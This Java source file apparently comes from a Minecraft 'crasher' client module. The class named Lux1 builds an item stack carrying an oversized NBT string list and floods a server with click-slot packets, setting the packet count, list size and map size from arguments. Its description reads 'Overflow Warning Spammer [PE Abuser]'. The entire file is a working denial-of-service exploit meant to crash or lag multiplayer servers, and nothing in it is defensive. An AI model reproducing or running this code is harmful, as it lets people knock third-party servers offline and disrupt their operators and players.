package us.whitedev.crashers.impl;

import it.unimi.dsi.fastutil.ints.Int2ObjectMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.List;

public class Lux1 implements Crasher {
    public static boolean INVALID_TAG_ID = false;
    private static final String METHOD_NAME = "Lux1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        int mapSize = Integer.parseInt(args[4]);
        setEnabled(true);
        INVALID_TAG_ID = true;

        NbtCompound comp = new NbtCompound();
        NbtList listtag = new NbtList();
        for (int i = 0; i < size; i++) listtag.add(NbtString.of("xynis"));
        comp.put("xynis", listtag);
        ItemStack is = new ItemStack(Items.CHERRY_CHEST_BOAT);
        is.setNbt(comp);

        Int2ObjectMap<ItemStack> int2objectmap = new Int2ObjectOpenHashMap<>();
        for (int i = 0; i < mapSize; ++i) int2objectmap.put(i, is);

        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, is, int2objectmap));

        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);
        setEnabled(false);
        INVALID_TAG_ID = false;
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[148], size[1000], map-size[1]"; }
    @Override public String getDescription() { return "Overflow Warning Spammer [PE Abuser]"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Power", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Map Size", OptionType.INTEGER)
        );
    }
}
